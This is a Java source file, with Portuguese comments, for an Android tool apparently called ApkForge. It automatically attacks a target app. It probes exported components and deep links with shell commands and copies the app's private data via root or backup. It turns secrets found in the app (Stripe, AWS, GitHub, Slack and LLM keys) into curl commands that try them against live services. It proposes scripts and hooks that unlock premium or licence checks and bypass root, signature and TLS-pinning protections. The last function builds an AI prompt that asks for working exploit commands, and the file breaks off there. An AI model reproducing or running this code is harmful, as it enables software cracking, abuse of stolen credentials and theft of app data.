// [MAHI68] ApkForge — perfil de segurança do app + testes automáticos de exploit
// (componentes exportados, run-as, dados locais, hooks do agente) + o que dá para modificar.
package com.anon.flex;

import android.app.Activity;

import org.json.JSONArray;
import org.json.JSONObject;

import java.util.ArrayList;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Locale;
import java.util.Set;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

final class ApkForge {
    private ApkForge() {}

    private static String shq(String s) {
        return "'" + (s == null ? "" : s.replace("'", "'\\''")) + "'";
    }

    private static boolean sigHas(JSONObject sig, String cat, String sub) {
        try {
            JSONArray arr = sig.optJSONArray(cat);
            if (arr == null) return false;
            String q = sub.toLowerCase(Locale.US);
            for (int i = 0; i < arr.length(); i++) {
                JSONObject o = arr.optJSONObject(i);
                if (o != null && o.optString("label", "").toLowerCase(Locale.US).contains(q)) return true;
            }
        } catch (Throwable ignored) {}
        return false;
    }

    private static String resolveComp(String pkg, String name) {
        if (name == null) return "";
        name = name.trim();
        if (name.length() == 0) return "";
        if (name.startsWith(".")) return pkg + name;
        if (name.indexOf('.') < 0) return pkg + "." + name;
        return name;
    }

    private static String attrOf(String tag, String qname) {
        try {
            Matcher m = Pattern.compile(qname + "=\"([^\"]*)\"").matcher(tag);
            return m.find() ? m.group(1) : "";
        } catch (Throwable t) { return ""; }
    }

    private static String providerAuthority(String mfText, String comp) {
        try {
            Matcher m = Pattern.compile("<provider\\b[^>]*>").matcher(mfText);
            while (m.find()) {
                String tag = m.group();
                String name = resolveComp("", attrOf(tag, "android:name"));
                String auth = attrOf(tag, "android:authorities");
                if (auth.length() == 0) continue;
                if (name.equals(comp) || attrOf(tag, "android:name").equals(comp)) {
                    int comma = auth.indexOf(',');
                    return comma > 0 ? auth.substring(0, comma) : auth;
                }
            }
        } catch (Throwable ignored) {}
        return "";
    }

    private static boolean isLauncherActivity(String mfText, String pkg, String comp) {
        try {
            String shortName = comp;
            int dot = comp.lastIndexOf('.');
            if (dot >= 0) shortName = comp.substring(dot + 1);
            Matcher m = Pattern.compile("<activity\\b[^>]*>(.*?)</activity>", Pattern.DOTALL).matcher(mfText);
            while (m.find()) {
                String block = m.group();
                String head = block.substring(0, block.indexOf('>') + 1);
                String nm = attrOf(head, "android:name");
                if (nm.length() == 0) continue;
                String full = resolveComp(pkg, nm);
                if (full.equals(comp) || nm.equals(comp) || nm.equals("." + shortName) || nm.equals(shortName)) {
                    return block.contains("android.intent.action.MAIN") && block.contains("android.intent.category.LAUNCHER");
                }
            }
        } catch (Throwable ignored) {}
        return false;
    }

    private static String probe(Activity a, String cmd, int timeout) {
        try {
            Payload.Result r = Payload.sh(cmd, timeout);
            String o = r == null ? "" : (r.out == null ? "" : r.out.trim());
            if (o.length() == 0 && r != null && r.err != null) o = r.err.trim();
            if (o.length() > 280) o = o.substring(0, 280);
            return o;
        } catch (Throwable t) {
            return "";
        }
    }

    private static boolean looksBlocked(String o) {
        String l = o == null ? "" : o.toLowerCase(Locale.US);
        return l.contains("permission denial") || l.contains("securityexception") || l.contains("not exported")
                || l.contains("does not exist") || l.contains("unable to") || l.contains("unknown")
                || l.contains("error:") || l.contains("exception") || l.contains("not found") || l.contains("denied")
                || l.contains("not allowed") || l.contains("requires ");
    }

    private static void addTest(JSONArray tests, String id, String name, String status, String detail) {
        try {
            JSONObject o = new JSONObject();
            o.put("id", id);
            o.put("name", name);
            o.put("status", status);
            o.put("detail", detail == null ? "" : detail);
            tests.put(o);
        } catch (Throwable ignored) {}
    }

    private static void addVector(JSONArray vec, String sev, String kind, String title, String why, String cmd) {
        try {
            // collapse identical findings so repeated secrets/components don't duplicate presets
            for (int i = 0; i < vec.length(); i++) {
                JSONObject e = vec.optJSONObject(i);
                if (e != null && kind.equals(e.optString("kind", "")) && title.equals(e.optString("title", ""))) return;
            }
            JSONObject o = new JSONObject();
            o.put("sev", sev);
            o.put("kind", kind);
            o.put("title", title);
            o.put("why", why == null ? "" : why);
            o.put("cmd", cmd == null ? "" : cmd);
            vec.put(o);
        } catch (Throwable ignored) {}
    }

    private static String[] secretInfo(String s) {
        if (s == null || s.length() < 6) return null;
        String v = s.trim();
        String low = v.toLowerCase(Locale.US);
        if (v.startsWith("eyJ") && v.split("\\.").length == 3) {
            return new String[]{"jwt token", "echo " + shq(v) + " | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null  # ver claims; testar expiry/role e brute de segredo HS256"};
        }
        if (v.startsWith("AIza")) {
            return new String[]{"google api key", "curl -s \"https://maps.googleapis.com/maps/api/geocode/json?address=test&key=" + v + "\" | head -c 240"};
        }
        if (v.startsWith("AKIA") || v.startsWith("ASIA")) {
            return new String[]{"aws access key", "curl -s \"https://sts.amazonaws.com/?Action=GetCallerIdentity&Version=2011-06-15\" -H \"x-amz-security-token: <session>\" # testar chave " + v};
        }
        if (v.startsWith("sk_live_") || v.startsWith("sk_test_") || v.startsWith("rk_live_")) {
            return new String[]{"stripe secret key", "curl -s https://api.stripe.com/v1/charges -u " + shq(v + ":") + " | head -c 240"};
        }
        if (v.startsWith("ghp_") || v.startsWith("gho_") || v.startsWith("github_pat_")) {
            return new String[]{"github token", "curl -s -H \"Authorization: token " + v + "\" https://api.github.com/user | head -c 240"};
        }
        if (v.startsWith("glpat-")) {
            return new String[]{"gitlab token", "curl -s -H \"PRIVATE-TOKEN: " + v + "\" https://gitlab.com/api/v4/user | head -c 240"};
        }
        if (v.startsWith("xoxb-") || v.startsWith("xoxp-") || v.startsWith("xapp-")) {
            return new String[]{"slack token", "curl -s -H \"Authorization: Bearer " + v + "\" https://slack.com/api/auth.test | head -c 240"};
        }
        if (low.contains("hooks.slack.com/services/")) {
            return new String[]{"slack webhook", "curl -s -X POST -H 'Content-Type: application/json' -d '{\"text\":\"probe\"}' " + shq(v.startsWith("http") ? v : "https://" + v) + " | head -c 120"};
        }
        if (v.startsWith("sk-proj-") || v.startsWith("sk-ant-") || v.startsWith("sk-or-")) {
            return new String[]{"api key de LLM", "curl -s https://api.openai.com/v1/models -H \"Authorization: Bearer " + v + "\" | head -c 200  # ajustar host conforme o prefixo"};
        }
        if (low.startsWith("mongodb://") || low.startsWith("mongodb+srv://") || low.startsWith("postgres://")
                || low.startsWith("postgresql://") || low.startsWith("mysql://") || low.startsWith("redis://")
                || low.startsWith("jdbc:")) {
            return new String[]{"connection string de banco", "testar conexão direta: " + v + " (credenciais embutidas — dump de dados se a porta estiver exposta)"};
        }
        if (low.contains("firebaseio.com") || low.contains("firebasedatabase.app")) {
            String base = v.startsWith("http") ? v : "https://" + v;
            if (base.endsWith("/")) base = base.substring(0, base.length() - 1);
            return new String[]{"firebase database url", "curl -s " + shq(base + "/.json") + " | head -c 240"};
        }
        if (low.contains("amazonaws.com") || low.contains("blob.core.windows.net") || low.contains("storage.googleapis.com")) {
            return new String[]{"bucket/endpoint exposto", "curl -sI " + shq(v.startsWith("http") ? v : "https://" + v) + " | head -6  # testar listagem pública"};
        }
        if (v.startsWith("-----BEGIN")) {
            return new String[]{"chave privada embutida", "extrair a chave do dex e testar com openssl/ssh; se for chave de assinatura, permite clonar o app"};
        }
        if (low.startsWith("pk_live_") || low.startsWith("pk_test_")) {
            return new String[]{"stripe publishable key", "chave pública; combinar com o backend do app"};
        }
        if (low.contains("bearer ") || low.contains("apikey") || low.contains("api_key") || low.contains("secret")
                || low.contains("password") || low.contains("passwd")) {
            return new String[]{"segredo/token embutido", "curl -s -H \"Authorization: Bearer " + v + "\" \"https://<host>/?<rota>\" # troque pelo host da análise"};
        }
        return null;
    }

    static String autoTest(Activity a, String pkg) {
        JSONObject out = new JSONObject();
        try {
            if (!ApkWork.validPkg(pkg)) { out.put("error", "pacote inválido"); return out.toString(); }
            java.io.File wk = ApkWork.workFile(a, pkg);
            if (!wk.isFile()) { out.put("error", "abra o APK primeiro"); return out.toString(); }
            JSONObject audit = new JSONObject(ApkAudit.analyze(a, pkg));
            if (audit.has("error")) { out.put("error", audit.optString("error")); return out.toString(); }

            JSONObject sig = audit.optJSONObject("signals");
            if (sig == null) sig = new JSONObject();
            JSONObject man = audit.optJSONObject("manifest");
            if (man == null) man = new JSONObject();
            JSONArray exported = man.optJSONArray("exported");
            if (exported == null) exported = new JSONArray();
            JSONArray secrets = audit.optJSONArray("secrets");
            if (secrets == null) secrets = new JSONArray();
            JSONArray endpoints = audit.optJSONArray("endpoints");
            if (endpoints == null) endpoints = new JSONArray();
            JSONArray hosts = audit.optJSONArray("hosts");
            if (hosts == null) hosts = new JSONArray();
            JSONArray deepLinks = audit.optJSONArray("deepLinks");
            if (deepLinks == null) deepLinks = new JSONArray();
            JSONArray internalHosts = audit.optJSONArray("internalHosts");
            if (internalHosts == null) internalHosts = new JSONArray();
            JSONObject scan = audit.optJSONObject("scan");
            if (scan == null) scan = new JSONObject();
            String mfText = man.optString("text", "");

            boolean debuggable = man.optBoolean("debuggable", false);
            boolean cleartext = man.optBoolean("cleartext", false);
            boolean allowBackup = man.optBoolean("allowBackup", false);

            boolean packer = sigHas(sig, "pack", "packer");
            boolean sigCheck = sigHas(sig, "root", "assinatura");
            boolean rootCheck = sigHas(sig, "root", "detecção de root");
            boolean hookCheck = sigHas(sig, "root", "lsposed") || sigHas(sig, "root", "frida");
            boolean emuCheck = sigHas(sig, "root", "emulador");
            boolean installerCheck = sigHas(sig, "root", "instalador");
            boolean debugCheck = sigHas(sig, "root", "debuggable");
            boolean pinning = sigHas(sig, "crypto", "pinning");
            boolean dyn = sigHas(sig, "dyn", "dinâmico");
            boolean refl = sigHas(sig, "dyn", "reflexão");
            boolean webview = sigHas(sig, "ui", "webview");
            boolean lock = sigHas(sig, "lock", "premium") || sigHas(sig, "lock", "trial");
            JSONArray libs = scan.optJSONArray("libs");
            boolean hasLibs = libs != null && libs.length() > 0;

            int openExported = 0;
            List<JSONObject> openComps = new ArrayList<JSONObject>();
            for (int i = 0; i < exported.length(); i++) {
                JSONObject c = exported.optJSONObject(i);
                if (c == null || c.optBoolean("guarded", false)) continue;
                openExported++;
                openComps.add(c);
            }

            int score = 40;
            List<String> reasons = new ArrayList<String>();
            if (packer) { score += 25; reasons.add("packer/proteção comercial"); }
            if (sigCheck) { score += 10; reasons.add("checa assinatura"); }
            if (rootCheck) { score += 10; reasons.add("detecta root"); }
            if (hookCheck) { score += 10; reasons.add("detecta hook/frida/xposed"); }
            if (emuCheck) { score += 3; reasons.add("detecta emulador"); }
            if (installerCheck) { score += 2; reasons.add("checa instalador"); }
            if (debugCheck) { score += 3; reasons.add("checa debuggable"); }
            if (pinning) { score += 9; reasons.add("TLS pinning"); }
            if (dyn) { score += 3; reasons.add("código dinâmico"); }
            if (refl) { score += 2; reasons.add("reflexão"); }
            if (hasLibs) { score += 4; reasons.add("libs nativas"); }
            if (webview) { score -= 3; reasons.add("webview exposta"); }
            if (lock) { reasons.add("trava premium/licença"); }
            if (debuggable) { score -= 15; reasons.add("debuggable=true"); }
            if (cleartext) { score -= 8; reasons.add("cleartext http liberado"); }
            if (allowBackup) { score -= 5; reasons.add("allowBackup=true"); }
            if (openExported > 0) { score -= 6; reasons.add(openExported + " componente(s) exportado(s) sem permission"); }
            if (secrets.length() > 0) { score -= 6; reasons.add(secrets.length() + " segredo(s) no dex"); }
            if (score < 5) score = 5;
            if (score > 100) score = 100;
            String level = score <= 25 ? "aberto" : (score <= 45 ? "básico" : (score <= 65 ? "médio" : (score <= 82 ? "duro" : "fortificado")));

            JSONArray tests = new JSONArray();
            JSONArray vectors = new JSONArray();

            // ---- manifest ----
            addTest(tests, "debuggable", "debuggable", debuggable ? "vuln" : "ok",
                    debuggable ? "android:debuggable=true — debugger/run-as liberado"
                            : "android:debuggable=false");
            if (debuggable) {
                String ra = probe(a, "run-as " + pkg + " id 2>&1 | head -2", 6);
                addTest(tests, "run_as", "run-as (debug)", ra.length() > 0 && !looksBlocked(ra) ? "vuln" : "info",
                        "run-as " + pkg + " → " + (ra.length() > 0 ? ra : "sem saída"));
                addVector(vectors, "alta", "debug", "run-as como o app (debuggable)", "processo debuggable deixa ler/escrever o sandbox sem root",
                        "run-as " + pkg + " sh");
            }
            addTest(tests, "cleartext", "tráfego http sem TLS", cleartext ? "vuln" : "ok",
                    cleartext ? "usesCleartextTraffic=true — MITM direto em http" : "sem cleartext explícito");
            if (cleartext) {
                addVector(vectors, "alta", "network", "tráfego em claro", "sem TLS dá para interceptar/alterar respostas com proxy",
                        "mitmproxy -p 8080  # apontar o proxy do wifi e ver hosts " + (hosts.length() > 0 ? hosts.optString(0, "") : ""));
            }
            addTest(tests, "backup", "allowBackup", allowBackup ? "vuln" : "ok",
                    allowBackup ? "allowBackup=true — dados podem sair via backup/root" : "allowBackup=false");
            if (allowBackup) {
                addVector(vectors, "média", "backup", "backup do sandbox", "allowBackup=true permite cópia de prefs/banco",
                        "adb backup -f " + pkg + ".ab " + pkg + "  # ou: tar -cf /sdcard/Download/" + pkg + ".tgz /data/user/0/" + pkg);
            }
            boolean testOnly = man.optBoolean("testOnly", false);
            boolean legacy = man.optBoolean("requestLegacyExternalStorage", false);
            String sharedUid = man.optString("sharedUserId", "");
            if (testOnly) {
                addTest(tests, "test_only", "testOnly=true", "vuln", "apk de teste — recursos de debug liberados em alguns fluxos; patch para false no build");
                addVector(vectors, "média", "manifest", "testOnly=true", "marcado como build de teste; remover flag no manifest e rebuildar", "aba apk → manifest → application @android:testOnly=false");
            }
            if (legacy) {
                addTest(tests, "legacy_storage", "requestLegacyExternalStorage", "vuln", "acesso amplo a /sdcard em versões antigas");
                addVector(vectors, "média", "manifest", "requestLegacyExternalStorage=true", "armazenamento legado liberado: leitura de arquivos externos", "aba dados → arquivos → /sdcard/Android/data/" + pkg);
            }
            if (sharedUid.length() > 0) {
                addTest(tests, "shared_uid", "sharedUserId=" + sharedUid, "info", "compartilha uid com outro app da mesma assinatura — dados mútuos");
                addVector(vectors, "média", "manifest", "sharedUserId=" + sharedUid, "outro app com mesma assinatura acessa os dados deste; procurar o parceiro instalado", "pm list packages -U | grep uid  # achar app com o mesmo uid");
            }

            // ---- dados locais via root ----
            boolean dataAccess = false;
            String dataDetail = "";
            try {
                String dirs = probe(a, "ls -1 /data/user/0/" + pkg + " 2>/dev/null | tr '\\n' ' '", 8);
                String files = probe(a, "ls /data/user/0/" + pkg + "/shared_prefs /data/user/0/" + pkg + "/databases 2>/dev/null | head -20 | tr '\\n' ' '", 8);
                if (dirs.length() > 0) {
                    dataAccess = true;
                    dataDetail = "dirs: " + dirs + (files.length() > 0 ? " · prefs/db: " + files : "");
                } else dataDetail = "sem acesso ao sandbox";
            } catch (Throwable ignored) {}
            addTest(tests, "data", "sandbox do app", dataAccess ? "vuln" : "info",
                    dataAccess ? ("root acessa /data/user/0/" + pkg + " — " + dataDetail) : dataDetail);

            // ---- componentes exportados: probe real ----
            int probed = 0;
            for (int i = 0; i < openComps.size() && probed < 8; i++) {
                JSONObject c = openComps.get(i);
                String kind = c.optString("kind", "");
                String name = c.optString("name", "");
                String comp = resolveComp(pkg, name);
                if (comp.length() == 0) continue;
                String cmd = null;
                String cid = "exp_" + probed;
                String cname = kind + " " + comp;
                if ("activity".equals(kind) || "activity-alias".equals(kind)) {
                    if (isLauncherActivity(mfText, pkg, comp)) {
                        addTest(tests, cid, cname, "info", "launcher exported (normal)");
                        continue;
                    }
                    cmd = "am start -W -n " + pkg + "/" + comp + " 2>&1 | head -6";
                } else if ("receiver".equals(kind)) {
                    cmd = "am broadcast -n " + pkg + "/" + comp + " --es anon_probe 1 2>&1 | head -4";
                } else if ("service".equals(kind)) {
                    cmd = "am start-service -n " + pkg + "/" + comp + " --es anon_probe 1 2>&1 | head -4";
                } else if ("provider".equals(kind)) {
                    String auth = providerAuthority(mfText, comp);
                    if (auth.length() == 0) {
                        addTest(tests, cid, cname, "info", "exported sem authorities mapeadas no manifest");
                        continue;
                    }
                    cmd = "content query --uri " + shq("content://" + auth) + " --projection _id 2>&1 | head -3";
                    if (c.optBoolean("grantUri", false)) {
                        addVector(vectors, "média", "component", "provider com grantUriPermissions: " + name,
                                "concede URI temporária a quem chamar — testar content:// traversal e leitura de arquivos",
                                "content query --uri content://" + auth + " 2>&1 | head -5");
                    }
                }
                if (cmd == null) continue;
                probed++;
                String o = probe(a, cmd, 8);
                if ("service".equals(kind) && o.toLowerCase(Locale.US).contains("unknown")) {
                    o = probe(a, "am startservice -n " + pkg + "/" + comp + " --es anon_probe 1 2>&1 | head -4", 8);
                }
                boolean open = o.length() > 0 && !looksBlocked(o);
                addTest(tests, cid, cname, open ? "vuln" : (o.length() == 0 ? "info" : "ok"),
                        (open ? "abrível por outro app — " : "bloqueado/erro — ") + (o.length() > 0 ? o : "sem saída"));
                if (open) addVector(vectors, "alta", "component", kind + " exportado: " + name,
                        "sem android:permission — qualquer app dispara com intent explícito", cmd.replace(" 2>&1 | head -6", "").replace(" 2>&1 | head -4", "").replace(" 2>&1 | head -3", ""));
                if (open && c.optBoolean("taskAffinity", false) && ("activity".equals(kind) || "activity-alias".equals(kind))) {
                    addVector(vectors, "info", "component", "taskAffinity em " + name,
                            "risco de task hijacking: activity exportada com affinity do app", "am start -n " + pkg + "/" + comp);
                }
            }
            if (openExported == 0) addTest(tests, "exported", "componentes exportados", "ok", "nenhum componente exportado sem permission");

            // ---- deep links (probe real via am start) ----
            int dlCount = 0;
            for (int i = 0; i < deepLinks.length() && dlCount < 4; i++) {
                String d = deepLinks.optString(i, "");
                Matcher sm = Pattern.compile("scheme=\"([^\"]+)\"").matcher(d);
                if (!sm.find()) continue;
                String scheme = sm.group(1);
                Matcher hm = Pattern.compile("host=\"([^\"]+)\"").matcher(d);
                String host = hm.find() ? hm.group(1) : "";
                Matcher pm2 = Pattern.compile("(?:path|pathPrefix|pathPattern)=\"([^\"]+)\"").matcher(d);
                String path = pm2.find() ? pm2.group(1) : "";
                if (host.length() == 0 && path.length() == 0) continue;
                String uri = scheme + "://" + host + (path.length() > 0 && !path.equals("/") ? (path.startsWith("/") ? path : "/" + path) : "");
                // resolve first: never launch another app (e.g. kiwix://) that happens to own the scheme
                String resolved = probe(a, "cmd package resolve-activity --brief -a android.intent.action.VIEW -d " + shq(uri) + " 2>&1 | tail -1", 6);
                String comp = "";
                for (String rl : resolved.split("[\\r\\n]+")) {
                    String t = rl.trim();
                    if (t.indexOf('/') > 0) comp = t;
                }
                boolean selfComp = comp.startsWith(pkg + "/");
                String cmd = "am start -W -n " + comp + " -a android.intent.action.VIEW -d " + shq(uri) + " 2>&1 | head -4";
                String o = selfComp ? probe(a, cmd, 8) : "";
                boolean open = selfComp && o.length() > 0 && !looksBlocked(o);
                dlCount++;
                if (!selfComp) {
                    addTest(tests, "deeplink_" + dlCount, "deep link " + uri, "info",
                            "resolver: " + (comp.length() > 0 ? comp : "nenhum componente") + " — não é deste app, probe ignorado");
                    continue;
                }
                addTest(tests, "deeplink_" + dlCount, "deep link " + uri, open ? "vuln" : (o.length() == 0 ? "info" : "ok"),
                        (open ? "abre activity via URI externa — " : "não abriu/erro — ") + (o.length() > 0 ? o : "sem saída"));
                String shownCmd = "am start -W -n " + comp + " -a android.intent.action.VIEW -d " + shq(uri);
                addVector(vectors, "média", "deeplink", "deep link " + uri,
                        "parâmetros de intent vêm de fora; testar path traversal, open redirect e injeção de extras",
                        shownCmd + "  # variar path e extras (--es url, --es next, --es token)");
            }

            // ---- hosts internos / dev ----
            if (internalHosts.length() > 0) {
                String ih = internalHosts.optString(0, "");
                StringBuilder all = new StringBuilder();
                for (int i = 0; i < internalHosts.length() && i < 5; i++) {
                    if (i > 0) all.append(", ");
                    all.append(internalHosts.optString(i, ""));
                }
                addTest(tests, "internal_host", "host interno/dev no dex", "vuln",
                        internalHosts.length() + " host(s): " + all);
                addVector(vectors, "alta", "network", "host interno " + ih,
                        "endereço de rede local/staging embutido — na mesma wifi dá para probe HTTP e achar painéis/APIs de debug",
                        "curl -s -m 4 -i " + shq("http://" + ih + "/") + " | head -20");
            }

            // ---- segredos ----
            int secTested = 0;
            for (int i = 0; i < secrets.length() && secTested < 12; i++) {
                String s = secrets.optString(i, "");
                String[] info = secretInfo(s);
                if (info == null) continue;
                String shown = s.length() > 48 ? s.substring(0, 48) + "…" : s;
                addTest(tests, "secret_" + i, "segredo: " + info[0], "vuln", shown + " · teste: " + info[1]);
                addVector(vectors, "alta", "secret", info[0], "chave " + shown + " — testar contra o serviço/endpoint",
                        info[1]);
                secTested++;
            }

            // ---- endpoints ----
            if (endpoints.length() > 0) {
                addTest(tests, "endpoints", "endpoints de api/auth", "info",
                        endpoints.length() + " rotas no dex: " + endpoints.optString(0, "") + (endpoints.length() > 1 ? " · …" : ""));
                addVector(vectors, "média", "api", "brute/probe de " + endpoints.length() + " endpoint(s)",
                        "rotas de login/código/licença: testar replay, força bruta e IDOR — o card de brute da análise dispara o probe",
                        "abra a aba análise → brute / probe http (" + endpoints.length() + " rotas mapeadas)");
            }

            // ---- agente: métodos de trava/root/assinatura ----
            int cands = 0;
            String[] candKinds = new String[]{"", ""};
            try {
                JSONObject ap = new JSONObject(Agent.plan(a, pkg));
                JSONArray ca = ap.optJSONArray("candidates");
                if (ca != null) {
                    cands = ca.length();
                    Set<String> ks = new LinkedHashSet<String>();
                    for (int i = 0; i < ca.length(); i++) {
                        JSONObject co = ca.optJSONObject(i);
                        if (co != null) ks.add(co.optString("kind", "?"));
                    }
                    List<String> kl = new ArrayList<String>(ks);
                    candKinds[0] = kl.size() > 0 ? kl.get(0) : "";
                    candKinds[1] = kl.size() > 1 ? kl.get(1) : "";
                }
            } catch (Throwable ignored) {}
            if (cands > 0) {
                addTest(tests, "hooks", "métodos de trava/checagem", "vuln",
                        cands + " método(s) mapeados (" + (candKinds[0] + (candKinds[1].length() > 0 ? "/" + candKinds[1] : "")) + ") — hookáveis por mod");
                addVector(vectors, "alta", "hook", "hooks gerados pelo agente (" + cands + ")",
                        "retorno forçado em premium/root/assinatura/trial dentro do processo do app",
                        "mods → abrir a aba exploit na análise e usar 'aplicar hooks' (salva mod 'auto: liberar app')");
            } else {
                addTest(tests, "hooks", "métodos de trava/checagem", "info",
                        "nenhum método de premium/root reconhecido pelo agente — tente auto-hack ou hook manual");
            }
            if (lock) {
                addVector(vectors, "alta", "lock", "trava de premium/licença",
                        "tentar forçar retorno true em isPremium/checkLicense ou interceptar a resposta do servidor",
                        "sh /data/adb/anon_phone/tools/autohack.sh " + pkg);
            }
            if (rootCheck || sigCheck || hookCheck) {
                addVector(vectors, "média", "bypass", "detecção de root/assinatura/hook",
                        "bypass por hook Java (mod) ou camada nativa Zygisk (esconde /data/adb, su, lsposed via JNI)",
                        "sh /data/adb/anon_phone/tools/knative.sh on " + pkg);
            }
            if (pinning) {
                addVector(vectors, "média", "pinning", "TLS pinning",
                        "hook X509TrustManager/OkHttp CertificatePinner ou patch de strings de pinning; depois MITM",
                        "hooks em javax.net.ssl.X509TrustManager / okhttp3.CertificatePinner (ver análise → crypto)");
            }
            if (packer) {
                addVector(vectors, "média", "packer", "packer/proteção comercial",
                        "dex original carregado em memória — hook attachBaseContext/ClassLoader e dump via /proc/<pid>/maps",
                        "mod js hook em attachBaseContext; ou dump de memória do processo");
            }
            if (webview) {
                addVector(vectors, "média", "webview", "WebView + JS bridge",
                        "inspecionar addJavascriptInterface; injetar javascript: via URL/deep link; avaliar shouldOverrideUrlLoading",
                        "testar javascript:alert(1) nas URLs do app; listar objetos expostos");

            }
            if (hasLibs) {
                addVector(vectors, "info", "native", "libs nativas (" + libs.length() + ")",
                        "código nativo pode conter checagens/pinning/chaves — strings, JNI exports e desmontagem",
                        "strings lib/arm64-v8a/<lib>.so | grep -iE 'premium|root|license|secret|http'");
            }

            // ---- mods disponíveis (o que dá para modificar) ----
            JSONArray mutable = new JSONArray();
            String[][] mut = {
                    {"hooks", "aplicar hooks (agente)", cands > 0 ? (cands + " métodos prontos — salva mod e compila flex-mods.json") : "nenhum candidato encontrado agora", cands > 0 ? "1" : "0"},
                    {"autohack", "auto-hack (preset)", "varre o dex e gera mod de premium/ads/root/assinatura via script", "1"},
                    {"manifest", "manifest (AXML)", "debuggable, cleartext, backup, exported, versionCode/Name, package", "1"},
                    {"raw", "qualquer arquivo do zip", "texto, base64, hex; find-replace de bytes; adicionar/remover entradas", "1"},
                    {"dex", "strings em todas as dex", "troca em massa de strings ASCII do mesmo tamanho", "1"},
                    {"clone", "clonar pacote", "novo package + authorities + permissões próprias", "1"},
                    {"screen", "tela injetada no app", "botão flutuante + painel de funções (mods → tela)", "1"},
                    {"prefs", "prefs/banco via root", dataAccess ? "sandbox acessível: shared_prefs, databases, files" : "sandbox não acessível", dataAccess ? "1" : "0"},
                    {"brute", "brute/probe endpoints", endpoints.length() + " endpoint(s) mapeados na análise", endpoints.length() > 0 ? "1" : "0"}
            };
            for (String[] m : mut) {
                JSONObject o = new JSONObject();
                o.put("id", m[0]);
                o.put("title", m[1]);
                o.put("detail", m[2]);
                o.put("available", "1".equals(m[3]));
                mutable.put(o);
            }

            // ---- escopo LSPosed ----
            try {
                JSONObject sc = new JSONObject(AppScope.list(a));
                JSONArray lsp = sc.optJSONArray("lsposed");
                boolean inScope = false;
                if (lsp != null) for (int i = 0; i < lsp.length(); i++) if (pkg.equals(lsp.optString(i))) inScope = true;
                addTest(tests, "scope", "escopo LSPosed (mods/tela)", inScope ? "ok" : "info",
                        inScope ? "app no escopo do ANON Flex — hooks e tela injetada funcionam"
                                : "app fora do escopo — adicione em mods/LSPosed para hooks e tela");
            } catch (Throwable ignored) {}

            JSONObject profile = new JSONObject();
            profile.put("score", score);
            profile.put("level", level);
            profile.put("reasons", new JSONArray(reasons));
            profile.put("summary", "padrão de segurança: " + level + " (" + score + "/100)"
                    + (reasons.isEmpty() ? "" : " — " + join(reasons, ", ")));

            // contexto compacto para a IA (evita re-analisar o dex)
            try {
                JSONObject ax = new JSONObject();
                JSONArray secEx = new JSONArray();
                for (int i = 0; i < secrets.length() && i < 10; i++) secEx.put(secrets.optString(i));
                ax.put("secrets", secEx);
                JSONArray epEx = new JSONArray();
                for (int i = 0; i < endpoints.length() && i < 12; i++) epEx.put(endpoints.optString(i));
                ax.put("endpoints", epEx);
                JSONArray hsEx = new JSONArray();
                for (int i = 0; i < hosts.length() && i < 12; i++) hsEx.put(hosts.optString(i));
                ax.put("hosts", hsEx);
                ax.put("internalHosts", internalHosts);
                JSONObject manEx = new JSONObject();
                manEx.put("debuggable", debuggable);
                manEx.put("cleartext", cleartext);
                manEx.put("allowBackup", allowBackup);
                manEx.put("testOnly", testOnly);
                manEx.put("requestLegacyExternalStorage", legacy);
                manEx.put("sharedUserId", sharedUid);
                ax.put("manifest", manEx);
                out.put("audit", ax);
            } catch (Throwable ignored) {}

            out.put("ok", true);
            out.put("pkg", pkg);
            out.put("profile", profile);
            out.put("tests", tests);
            out.put("vectors", vectors);
            out.put("mutable", mutable);
            out.put("hooks", cands);
            out.put("scan", scan);
            return out.toString();
        } catch (Throwable t) {
            try { out.put("error", String.valueOf(t)); } catch (Throwable ignored) {}
            return out.toString();
        }
    }

    // IA: lê o resultado do auto-teste e devolve ideias de exploit com comandos
    static String aiExploit(Activity a, String pkg) {
        JSONObject out = new JSONObject();
        try {
            if (!ApkWork.validPkg(pkg)) { out.put("ok", false); out.put("error", "pacote inválido"); return out.toString(); }
            JSONObject forge = new JSONObject(autoTest(a, pkg));
            if (forge.has("error")) return forge.toString();
            StringBuilder ctx = new StringBuilder();
            ctx.append("app: ").append(pkg).append('\n');
            JSONObject profile = forge.optJSONObject("profile");
            if (profile != null) ctx.append("perfil: ").append(profile.optString("summary", "")).append('\n');
            JSONArray tests = forge.optJSONArray("tests");
            if (tests != null) {
                int n = 0;
                for (int i = 0; i < tests.length() && n < 10; i++) {
                    JSONObject t = tests.optJSONObject(i);
                    if (t == null || !"vuln".equals(t.optString("status", ""))) continue;
                    String d = t.optString("detail", "");
                    if (d.length() > 110) d = d.substring(0, 110);
                    ctx.append("achado: ").append(t.optString("name", "")).append(" — ").append(d).append('\n');
                    n++;
                }
            }
            JSONArray vectors = forge.optJSONArray("vectors");
            if (vectors != null) {
                int n = 0;
                for (int i = 0; i < vectors.length() && n < 10; i++) {
                    JSONObject v = vectors.optJSONObject(i);
                    if (v == null) continue;
                    ctx.append("vetor: ").append(v.optString("title", ""));
                    String c = v.optString("cmd", "");
                    if (c.length() > 0) ctx.append(" | ").append(c.length() > 130 ? c.substring(0, 130) : c);
                    ctx.append('\n');
                    n++;
                }
            }
            JSONObject ax = forge.optJSONObject("audit");
            if (ax != null) {
                JSONArray sec = ax.optJSONArray("secrets");
                if (sec != null) for (int i = 0; i < sec.length() && i < 4; i++) {
                    String s = sec.optString(i, "");
                    ctx.append("segredo: ").append(s.length() > 70 ? s.substring(0, 70) : s).append('\n');
                }
                JSONArray ih = ax.optJSONArray("internalHosts");
                if (ih != null) for (int i = 0; i < ih.length() && i < 4; i++) {
                    ctx.append("host_interno: ").append(ih.optString(i, "")).append('\n');
                }
            }
            try {
                JSONObject plan = new JSONObject(Agent.plan(a, pkg));
                JSONArray cands = plan.optJSONArray("candidates");
                if (cands != null) for (int i = 0; i < cands.length() && i < 8; i++) {
                    JSONObject c = cands.optJSONObject(i);
                    if (c == null) continue;
                    ctx.append("hook: ").append(c.optString("class", "")).append('#')
                            .append(c.optString("method", "")).append(" -> ")
                            .append(c.optString("value", "true")).append('\n');
                }
            } catch (Throwable ignored) {}
            String prompt = "Liste os melhores exploits manuais para o app " + pkg + " no Brasil. "
                    + "Uma linha curta por ideia no formato: nome — comando real (am start, am broadcast, content query, run-as, curl, pm, ls, cat, id, sh, strings, dumpsys, stat, tar). "
                    + "Máximo 6 linhas, sem markdown, sem explicação.";
